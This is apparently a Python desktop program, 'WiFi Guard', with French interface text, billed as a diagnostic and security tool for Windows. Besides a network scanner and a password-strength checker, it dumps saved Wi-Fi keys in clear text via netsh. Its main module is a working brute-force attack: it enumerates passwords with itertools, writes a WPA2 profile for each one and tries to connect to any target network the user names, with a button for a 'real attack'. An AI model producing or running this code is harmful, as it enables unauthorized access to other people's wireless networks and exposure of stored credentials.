import os
import subprocess
import tkinter as tk
from tkinter import messagebox
import customtkinter as ctk
import re
import itertools
import string
import time
import threading

# Configuration du thème
ctk.set_appearance_mode("Dark")
ctk.set_default_color_theme("blue")

class WifiApp(ctk.CTk):
    def __init__(self):
        super().__init__()

        self.title("WiFi Guard - Diagnostic & Security v1.0")
        self.geometry("1100x700")
        self.protocol("WM_DELETE_WINDOW", self.on_closing)

        # Layout Configuration
        self.grid_columnconfigure(1, weight=1)
        self.grid_rowconfigure(0, weight=1)

        # Sidebar
        self.sidebar = ctk.CTkFrame(self, width=220, corner_radius=0)
        self.sidebar.grid(row=0, column=0, sticky="nsew")
        
        self.logo_label = ctk.CTkLabel(self.sidebar, text="WIFI GUARD", font=ctk.CTkFont(size=24, weight="bold"))
        self.logo_label.pack(pady=30, padx=20)

        self.scan_button = ctk.CTkButton(self.sidebar, text="🔍 Scanner Réseaux", command=self.scan_networks, height=40)
        self.scan_button.pack(pady=10, padx=20, fill="x")

        self.pass_button = ctk.CTkButton(self.sidebar, text="🔑 Mes Mots de Passe", command=self.show_saved_passwords, height=40)
        self.pass_button.pack(pady=10, padx=20, fill="x")

        self.check_pwd_button = ctk.CTkButton(self.sidebar, text="🛡️ Tester Robustesse", command=self.show_password_tester, height=40)
        self.check_pwd_button.pack(pady=10, padx=20, fill="x")

        self.brute_button = ctk.CTkButton(self.sidebar, text="⚙️ Générateur (itertools)", command=self.show_brute_force_simulator, height=40, fg_color="#d35400", hover_color="#e67e22")
        self.brute_button.pack(pady=10, padx=20, fill="x")

        self.credits_label = ctk.CTkLabel(self.sidebar, text="Powered by Antigravity", font=("Inter", 10))
        self.credits_label.pack(side="bottom", pady=20)

        # Main Scrollable Frame
        self.main_frame = ctk.CTkScrollableFrame(self, label_text="Tableau de Bord")
        self.main_frame.grid(row=0, column=1, padx=20, pady=20, sticky="nsew")

    def on_closing(self):
        """Arrêt propre de l'application."""
        self.stop_attack = True
        self.destroy()

    def clear_main_frame(self, title):
        self.main_frame.configure(label_text=title)
        for widget in self.main_frame.winfo_children():
            widget.destroy()

    def scan_networks(self):
        """Scanne les réseaux Wi-Fi réels à proximité via netsh avec un parsing robuste."""
        self.clear_main_frame("Réseaux à Proximité")
        
        loading_label = ctk.CTkLabel(self.main_frame, text="Recherche en cours...", font=("Inter", 14, "italic"))
        loading_label.pack(pady=20)
        self.update()

        try:
            output = subprocess.check_output(["netsh", "wlan", "show", "networks"]).decode('utf-8', errors="ignore")
            loading_label.destroy()

            networks = []
            current_net = {}
            
            lines = output.split('\n')
            for line in lines:
                line = line.strip()
                if not line: continue
                
                if line.startswith("SSID"):
                    if current_net and "ssid" in current_net:
                        networks.append(current_net)
                    parts = line.split(":", 1)
                    ssid = parts[1].strip() if len(parts) > 1 else "Unknown"
                    current_net = {"ssid": ssid}
                elif "Authentification" in line or "Authentication" in line:
                    parts = line.split(":", 1)
                    current_net["auth"] = parts[1].strip() if len(parts) > 1 else "Inconnu"
                elif "Signal" in line:
                    parts = line.split(":", 1)
                    current_net["signal"] = parts[1].strip() if len(parts) > 1 else "?"

            if current_net and "ssid" in current_net:
                networks.append(current_net)

            if not networks:
                ctk.CTkLabel(self.main_frame, text="Aucun réseau détecté.", text_color="#ff5555", font=("Inter", 14, "bold")).pack(pady=10)
                return

            for net in networks:
                ssid = net.get("ssid", "Inconnu")
                auth = net.get("auth", "Ouvert")
                frame = ctk.CTkFrame(self.main_frame)
                frame.pack(fill="x", pady=5, padx=5)
                ctk.CTkLabel(frame, text=f"📶 {ssid}", font=("Inter", 14, "bold")).pack(side="left", padx=15, pady=10)
                ctk.CTkLabel(frame, text=f"Sécurité: {auth}", font=("Inter", 12)).pack(side="right", padx=15)
                
        except Exception as e:
            if 'loading_label' in locals(): loading_label.destroy()
            ctk.CTkLabel(self.main_frame, text=f"Erreur de scan : {e}", text_color="#ff5555").pack(pady=20)

    def show_saved_passwords(self):
        """Affiche les mots de passe enregistrés sur l'ordinateur."""
        self.clear_main_frame("Mots de Passe Enregistrés")
        
        try:
            data = subprocess.check_output(['netsh', 'wlan', 'show', 'profiles']).decode('utf-8', errors="ignore").split('\n')
            profiles = [i.split(":")[1][1:-1] for i in data if "Profil Tous les utilisateurs" in i or "All User Profile" in i]

            if not profiles:
                 ctk.CTkLabel(self.main_frame, text="Aucun profil WiFi enregistré trouvé.").pack(pady=20)
                 return

            for i in profiles:
                try:
                    results = subprocess.check_output(['netsh', 'wlan', 'show', 'profile', i, 'key=clear']).decode('utf-8', errors="ignore").split('\n')
                    pwd_lines = [b.split(":")[1][1:-1] for b in results if "Contenu de la cl" in b or "Key Content" in b]
                    pwd = pwd_lines[0] if pwd_lines else "Open / No Pass"
                    
                    frame = ctk.CTkFrame(self.main_frame)
                    frame.pack(fill="x", pady=5, padx=5)
                    ctk.CTkLabel(frame, text=f"🏠 {i}", font=("Inter", 13, "bold")).pack(side="left", padx=10, pady=10)
                    pwd_field = ctk.CTkEntry(frame, width=200); pwd_field.insert(0, pwd); pwd_field.configure(state="readonly"); pwd_field.pack(side="right", padx=10)
                    ctk.CTkButton(frame, text="Copier", width=60, command=lambda p=pwd: self.copy_to_clipboard(p)).pack(side="right", padx=5)
                except Exception: continue
        except Exception as e:
            ctk.CTkLabel(self.main_frame, text=f"Erreur : {e}", text_color="#ff5555").pack(pady=20)

    def show_password_tester(self):
        """Interface pour tester la force d'un mot de passe."""
        self.clear_main_frame("Audit de Sécurité - Robustesse")
        ctk.CTkLabel(self.main_frame, text="Testez la résistance de votre mot de passe.").pack(pady=10)
        self.pwd_entry = ctk.CTkEntry(self.main_frame, placeholder_text="Entrez un mot de passe...", width=400, height=40, show="*"); self.pwd_entry.pack(pady=20)
        ctk.CTkButton(self.main_frame, text="Analyser", command=self.analyze_password).pack(pady=10)
        self.result_frame = ctk.CTkFrame(self.main_frame); self.result_frame.pack(pady=20, fill="x", padx=40)
        self.strength_label = ctk.CTkLabel(self.result_frame, text="Résultat : ---", font=("Inter", 16, "bold")); self.strength_label.pack(pady=15)

    def analyze_password(self):
        pwd = self.pwd_entry.get()
        if not pwd: return
        score = 0
        if len(pwd) >= 12: score += 2
        elif len(pwd) >= 8: score += 1
        if any(c.isupper() for c in pwd): score += 1
        if any(c.isdigit() for c in pwd): score += 1
        if any(c in string.punctuation for c in pwd): score += 1
        if score >= 5: self.strength_label.configure(text="🔥 TRÈS FORT", text_color="#1fcf8d")
        elif score >= 3: self.strength_label.configure(text="⚖️ MODÉRÉ", text_color="#ffcc00")
        else: self.strength_label.configure(text="💀 FAIBLE", text_color="#ff5555")

    def create_wifi_profile(self, ssid, password):
        """Crée un fichier XML de profil WiFi pour Windows."""
        profile_xml = f"""<?xml version="1.0"?>
<WLANProfile xmlns="http://www.microsoft.com/networking/WLAN/profile/v1">
    <name>{ssid}</name>
    <SSIDConfig>
        <SSID>
            <name>{ssid}</name>
        </SSID>
    </SSIDConfig>
    <connectionType>ESS</connectionType>
    <connectionMode>manual</connectionMode>
    <MSM>
        <security>
            <authEncryption>
                <authentication>WPA2PSK</authentication>
                <encryption>AES</encryption>
                <useOneX>false</useOneX>
            </authEncryption>
            <sharedKey>
                <keyType>passPhrase</keyType>
                <protected>false</protected>
                <keyMaterial>{password}</keyMaterial>
            </sharedKey>
        </security>
    </MSM>
</WLANProfile>"""
        file_path = f"{ssid}.xml"
        with open(file_path, "w") as f:
            f.write(profile_xml)
        return file_path

    def show_brute_force_simulator(self):
        """Interface pour le générateur de combinaisons itertools."""
        self.clear_main_frame("Générateur & Brute Force Réel")
        
        container = ctk.CTkFrame(self.main_frame)
        container.pack(pady=20, padx=20, fill="both", expand=True)

        ctk.CTkLabel(container, text="⚙️ Module de Récupération Brute Force", font=("Inter", 18, "bold")).pack(pady=10)
        
        # Target Selection
        target_frame = ctk.CTkFrame(container, fg_color="transparent")
        target_frame.pack(pady=10)
        ctk.CTkLabel(target_frame, text="Cible (SSID):").grid(row=0, column=0, padx=5)
        self.target_ssid_entry = ctk.CTkEntry(target_frame, placeholder_text="Ex: CANALBOX-XXXX", width=200)
        self.target_ssid_entry.grid(row=0, column=1, padx=5)

        # Options
        settings_frame = ctk.CTkFrame(container)
        settings_frame.pack(pady=10, padx=20, fill="x")

        ctk.CTkLabel(settings_frame, text="Paramètres de génération :", font=("Inter", 12, "bold")).pack(pady=5)
        
        opt_inner = ctk.CTkFrame(settings_frame, fg_color="transparent")
        opt_inner.pack(pady=5)
        
        ctk.CTkLabel(opt_inner, text="Long. :").grid(row=0, column=0, padx=5)
        self.length_var = tk.StringVar(value="8")
        ctk.CTkEntry(opt_inner, textvariable=self.length_var, width=50).grid(row=0, column=1, padx=5)

        self.use_digits = ctk.CTkCheckBox(opt_inner, text="0-9")
        self.use_digits.select(); self.use_digits.grid(row=0, column=2, padx=5)
        
        self.use_alpha = ctk.CTkCheckBox(opt_inner, text="a-z")
        self.use_alpha.grid(row=0, column=3, padx=5)

        self.use_symbols = ctk.CTkCheckBox(opt_inner, text="Symboles (!@#)")
        self.use_symbols.grid(row=0, column=4, padx=5)

        # Optimization Settings
        opt_speed = ctk.CTkFrame(settings_frame, fg_color="transparent")
        opt_speed.pack(pady=5)
        ctk.CTkLabel(opt_speed, text="Timeout (sec):").grid(row=0, column=0, padx=10)
        self.timeout_slider = ctk.CTkSlider(opt_speed, from_=0.5, to=5.0, number_of_steps=9)
        self.timeout_slider.set(1.5)
        self.timeout_slider.grid(row=0, column=1, padx=10)
        self.timeout_label = ctk.CTkLabel(opt_speed, text="1.5s")
        self.timeout_label.grid(row=0, column=2, padx=5)
        self.timeout_slider.configure(command=lambda v: self.timeout_label.configure(text=f"{float(v):.1f}s"))

        # Actions
        btn_frame = ctk.CTkFrame(container, fg_color="transparent")
        btn_frame.pack(pady=10)
        
        self.start_sim_btn = ctk.CTkButton(btn_frame, text="Simuler (Log)", command=lambda: self.start_brute_force(real=False))
        self.start_sim_btn.grid(row=0, column=0, padx=10)

        self.start_real_btn = ctk.CTkButton(btn_frame, text="Démarrer l'Attaque Réelle", fg_color="#c0392b", hover_color="#e74c3c", command=lambda: self.start_brute_force(real=True))
        self.start_real_btn.grid(row=0, column=1, padx=10)

        self.stop_btn = ctk.CTkButton(btn_frame, text="🛑 ARRÊTER", fg_color="#555", hover_color="#777", command=self.stop_running_task, state="disabled")
        self.stop_btn.grid(row=0, column=2, padx=10)

        self.gen_log = ctk.CTkTextbox(container, height=250, width=550)
        self.gen_log.pack(pady=10, padx=20)
        self.gen_log.insert("0.0", "⚠️ MODE TURBO : La vitesse dépend de votre routeur. Un timeout trop bas peut échouer.\n\n")

    def stop_running_task(self):
        """Signale au worker de s'arrêter."""
        self.stop_attack = True
        self.log_to_ui("\n🛑 Demande d'arrêt envoyée...\n")
        self.stop_btn.configure(state="disabled")

    def log_to_ui(self, message):
        """Met à jour le log de manière thread-safe."""
        self.after(0, lambda: self._safe_log(message))

    def _safe_log(self, message):
        self.gen_log.insert("end", message)
        self.gen_log.see("end")

    def start_brute_force(self, real=False):
        ssid = self.target_ssid_entry.get().strip()
        if real and not ssid:
            messagebox.showwarning("Cible manquante", "Veuillez entrer le nom du réseau WiFi (SSID) cible."); return

        chars = ""
        if self.use_digits.get(): chars += string.digits
        if self.use_alpha.get(): chars += string.ascii_lowercase
        if self.use_symbols.get(): chars += string.punctuation
        
        try:
            length = int(self.length_var.get())
        except:
            messagebox.showerror("Erreur", "Longueur invalide"); return

        if not chars:
            messagebox.showwarning("Prudence", "Sélectionnez au moins un jeu de caractères"); return

        self.gen_log.delete("1.0", "end")
        self.stop_attack = False
        self.stop_btn.configure(state="normal")
        self.start_real_btn.configure(state="disabled")
        self.start_sim_btn.configure(state="disabled")
        
        mode = "RÉELLE (OPTIMISÉE)" if real else "SIMULÉE"
        self.log_to_ui(f"▶️ Lancement de l'attaque {mode} sur : {ssid if real else 'N/A'}\n")
        
        def worker():
            count = 0
            start_time = time.time()
            found = False
            timeout = self.timeout_slider.get()
            
            for combo in itertools.product(chars, repeat=length):
                if self.stop_attack:
                    self.log_to_ui("\n❌ Attaque interrompue par l'utilisateur.\n")
                    break

                pwd = "".join(combo)
                count += 1
                
                if real:
                    self.log_to_ui(f"[{count}] Essai: {pwd} ... ")
                    if self.attempt_connection(ssid, pwd, timeout):
                        self.log_to_ui("✅ SUCCÈS !\n")
                        self.log_to_ui(f"\n🏆 MOT DE PASSE TROUVÉ : {pwd}\n")
                        self.after(0, lambda p=pwd: messagebox.showinfo("Succès", f"Mot de passe trouvé : {p}"))
                        found = True
                        break
                    else:
                        self.log_to_ui("❌\n")
                else:
                    if count <= 500: 
                        self.log_to_ui(f"{pwd} ")
                    elif count % 1000 == 0:
                        # On ne fait rien d'autre que vérifier le stop_attack
                        pass

                if count >= 100000 and real: # Limite augmentée pour mode Turbo
                    self.log_to_ui("\n🛑 Limite de sécurité atteinte.")
                    break

            end_time = time.time()
            if not found:
                self.log_to_ui(f"\n\n🏁 Session terminée.\nTotal: {count} essais\nTemps: {end_time - start_time:.2f}s\n")
            
            # Réinitialisation de l'UI
            self.after(0, self.reset_ui_after_task)

        threading.Thread(target=worker, daemon=True).start()

    def reset_ui_after_task(self):
        self.stop_btn.configure(state="disabled")
        self.start_real_btn.configure(state="normal")
        self.start_sim_btn.configure(state="normal")

    def attempt_connection(self, ssid, password, timeout):
        """Tente de se connecter avec polling adaptatif pour plus de vitesse."""
        try:
            profile_path = self.create_wifi_profile(ssid, password)
            subprocess.run(["netsh", "wlan", "add", "profile", f"filename={profile_path}"], capture_output=True)
            subprocess.run(["netsh", "wlan", "connect", f"name={ssid}"], capture_output=True)
            
            # Polling adaptatif : on vérifie l'état toutes les 0.2s jusqu'au timeout
            start_check = time.time()
            success = False
            while time.time() - start_check < timeout:
                time.sleep(0.1)
                status = subprocess.check_output(["netsh", "wlan", "show", "interfaces"]).decode('utf-8', errors="ignore")
                if f" {ssid}" in status and ("Connecté" in status or "Connected" in status):
                    success = True
                    break
            
            os.remove(profile_path)
            return success
        except Exception:
            return False

    def copy_to_clipboard(self, text):
        self.clipboard_clear(); self.clipboard_append(text)
        messagebox.showinfo("Copié", "Mot de passe copié !")

if __name__ == "__main__":
    app = WifiApp()
    app.mainloop()

